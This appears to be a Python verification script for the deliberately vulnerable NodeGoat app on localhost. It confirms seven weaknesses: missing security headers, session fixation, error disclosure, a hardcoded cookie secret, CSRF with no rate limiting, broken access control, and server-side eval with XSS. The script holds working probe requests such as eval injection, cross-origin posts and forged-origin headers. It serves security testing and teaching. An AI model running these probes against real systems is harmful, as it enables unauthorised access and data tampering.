from __future__ import annotations

import base64
import hashlib
import hmac
import json
import os
import urllib.parse
from pathlib import Path

import requests
from cryptography import x509
from cryptography.hazmat.primitives.asymmetric import rsa

BASE_URL = os.environ.get("TARGET_URL", "http://127.0.0.1:4000")
ROOT_RGR = Path(__file__).resolve().parent.parent

def verify_all():
    results = {}

    r_home = requests.get(f"{BASE_URL}/", allow_redirects=False, timeout=5)
    sec_headers = [
        "X-Powered-By",
        "X-Frame-Options",
        "X-Content-Type-Options",
        "Content-Security-Policy",
        "Strict-Transport-Security",
        "Cache-Control",
        "Referrer-Policy",
    ]
    results["V-01"] = {
        "title": "Відсутність HTTP-заголовків безпеки та розкриття стеку (X-Powered-By)",
        "cwe": "CWE-693 / CWE-200 / CWE-1021",
        "request": f"GET {BASE_URL}/",
        "status_code": r_home.status_code,
        "headers": {h: r_home.headers.get(h) for h in sec_headers},
        "all_response_headers": dict(r_home.headers),
        "confirmed": (
            r_home.headers.get("X-Powered-By") == "Express"
            and r_home.headers.get("X-Frame-Options") is None
            and r_home.headers.get("X-Content-Type-Options") is None
            and r_home.headers.get("Content-Security-Policy") is None
        ),
    }

    sess = requests.Session()
    r_login_get = sess.get(f"{BASE_URL}/login", timeout=5)
    set_cookie_before = r_login_get.headers.get("Set-Cookie", "")
    sid_before = sess.cookies.get("connect.sid")

    r_login_post = sess.post(
        f"{BASE_URL}/login",
        data={"userName": "user1", "password": "User1_123"},
        allow_redirects=False,
        timeout=5,
    )
    set_cookie_after = r_login_post.headers.get("Set-Cookie", "")
    sid_after = sess.cookies.get("connect.sid")
    r_dash = sess.get(f"{BASE_URL}/dashboard", allow_redirects=False, timeout=5)

    results["V-02"] = {
        "title": "Небезпечна конфігурація сесійних cookie та фіксація сесії",
        "cwe": "CWE-614 / CWE-1004 / CWE-384 / CWE-613",
        "set_cookie_before_login": set_cookie_before,
        "sid_before_login": sid_before,
        "login_post_status": r_login_post.status_code,
        "login_post_location": r_login_post.headers.get("Location"),
        "set_cookie_after_login": set_cookie_after,
        "sid_after_login": sid_after,
        "sid_unchanged_after_login": sid_before == sid_after and sid_before is not None,
        "http_only_present": "httponly" in set_cookie_before.lower(),
        "samesite_present": "samesite" in set_cookie_before.lower(),
        "max_age_present": "max-age" in set_cookie_before.lower() or "expires" in set_cookie_before.lower(),
        "dashboard_status": r_dash.status_code,
        "confirmed": (
            "connect.sid" in set_cookie_before
            and "samesite" not in set_cookie_before.lower()
            and ("max-age" not in set_cookie_before.lower() and "expires" not in set_cookie_before.lower())
            and sid_before == sid_after
        ),
    }

    r_err = sess.get(f"{BASE_URL}/allocations/2?threshold='", timeout=5)
    results["V-03"] = {
        "title": "Розкриття деталей помилок БД та стеку у відповіді HTTP 500",
        "cwe": "CWE-209 / CWE-755 / CWE-532",
        "request": f"GET {BASE_URL}/allocations/2?threshold='",
        "status_code": r_err.status_code,
        "body_excerpt": r_err.text[:600],
        "confirmed": r_err.status_code == 500 and ("Internal Error" in r_err.text or "Mongo" in r_err.text or "Error" in r_err.text),
    }

    hardcoded_secret = "session_cookie_secret_key_here"
    raw_sid = urllib.parse.unquote(sid_after or "")
    sig_verified = False
    if raw_sid.startswith("s:") and "." in raw_sid:
        val, sig = raw_sid[2:].rsplit(".", 1)
        expected_sig = base64.b64encode(
            hmac.new(hardcoded_secret.encode("utf-8"), val.encode("utf-8"), hashlib.sha256).digest()
        ).decode("ascii").rstrip("=")
        sig_verified = hmac.compare_digest(sig, expected_sig)

    cert_path = ROOT_RGR / "NodeGoat_baseline" / "artifacts" / "cert" / "server.crt"
    if not cert_path.exists():
        cert_path = ROOT_RGR / "NodeGoat" / "artifacts" / "cert" / "server.crt"
    cert = x509.load_pem_x509_certificate(cert_path.read_bytes())
    pub = cert.public_key()
    key_bits = pub.key_size if isinstance(pub, rsa.RSAPublicKey) else None

    livereload_present = "livereload.js" in r_dash.text

    results["V-04"] = {
        "title": "Жорстко задані секрети за замовчуванням, незашифрований HTTP та прострочений сертифікат",
        "cwe": "CWE-798 / CWE-321 / CWE-319 / CWE-298",
        "cookie_hmac_verified_with_default_secret": sig_verified,
        "livereload_script_in_response": livereload_present,
        "cert_key_bits": key_bits,
        "cert_sig_algo": cert.signature_hash_algorithm.name if cert.signature_hash_algorithm else None,
        "cert_valid_from": str(cert.not_valid_before_utc.date()),
        "cert_valid_to": str(cert.not_valid_after_utc.date()),
        "confirmed": sig_verified and livereload_present and key_bits == 1024,
    }

    r_csrf = sess.post(
        f"{BASE_URL}/contributions",
        data={"preTax": "10", "afterTax": "5", "roth": "5"},
        headers={"Origin": "http://untrusted-site.local", "Referer": "http://untrusted-site.local/poc.html"},
        timeout=5,
    )
    large_payload = {"preTax": "1", "afterTax": "1", "roth": "1", "padding": "A" * (50 * 1024)}
    r_large = sess.post(f"{BASE_URL}/contributions", json=large_payload, timeout=5)

    login_statuses = []
    for i in range(10):
        rl = requests.post(
            f"{BASE_URL}/login",
            data={"userName": "user1", "password": f"WrongPass_{i}"},
            allow_redirects=False,
            timeout=5,
        )
        login_statuses.append(rl.status_code)

    results["V-05"] = {
        "title": "Відключений CSRF-захист, завищений ліміт тіла запиту та відсутність rate-limit",
        "cwe": "CWE-352 / CWE-770 / CWE-307",
        "csrf_cross_origin_status": r_csrf.status_code,
        "csrf_updated_successfully": "Contributions updated successfully" in r_csrf.text,
        "payload_50kb_json_status": r_large.status_code,
        "login_10_failures_statuses": login_statuses,
        "confirmed": (
            r_csrf.status_code == 200
            and "Contributions updated successfully" in r_csrf.text
            and r_large.status_code == 200
            and 429 not in login_statuses
        ),
    }

    r_ben_get = sess.get(f"{BASE_URL}/benefits", allow_redirects=False, timeout=5)
    r_ben_post = sess.post(
        f"{BASE_URL}/benefits",
        data={"userId": "3", "benefitStartDate": "2031-12-31"},
        allow_redirects=False,
        timeout=5,
    )
    results["V-06"] = {
        "title": "Відключена перевірка ролі адміністратора на маршруті /benefits та вразлива конфігурація Docker",
        "cwe": "CWE-862 / CWE-250 / CWE-1188",
        "logged_in_as": "user1 (non-admin)",
        "get_benefits_status": r_ben_get.status_code,
        "get_benefits_contains_other_users": ("Will" in r_ben_get.text and "Smith" in r_ben_get.text),
        "post_benefits_status": r_ben_post.status_code,
        "post_benefits_updated": "Benefits updated successfully" in r_ben_post.text,
        "confirmed": (
            r_ben_get.status_code == 200
            and "Will" in r_ben_get.text
            and "Benefits updated successfully" in r_ben_post.text
        ),
    }

    r_eval = sess.post(
        f"{BASE_URL}/contributions",
        data={"preTax": "2+3", "afterTax": "4", "roth": "1"},
        timeout=5,
    )
    r_xss_reflect = requests.post(
        f"{BASE_URL}/login",
        data={"userName": "nonexistent_<b>test</b>", "password": "x"},
        timeout=5,
    )
    results["V-07"] = {
        "title": "Відключене автоекранування шаблонізатора Swig (autoescape: false) та небезпечний eval()",
        "cwe": "CWE-79 / CWE-95",
        "eval_2_plus_3_status": r_eval.status_code,
        "eval_result_rendered_5_pct": ("5 %" in r_eval.text and "Contributions updated successfully" in r_eval.text),
        "swig_autoescape_disabled_raw_html_reflected": "nonexistent_<b>test</b>" in r_xss_reflect.text,
        "confirmed": (
            "5 %" in r_eval.text
            and "nonexistent_<b>test</b>" in r_xss_reflect.text
        ),
    }

    out_path = ROOT_RGR / "evidence_before.json"
    out_path.write_text(json.dumps(results, indent=2, ensure_ascii=False), encoding="utf-8")
    for vid, info in results.items():
        print(f"{vid}: confirmed={info['confirmed']} | {info['title']}")

if __name__ == "__main__":
    verify_all()
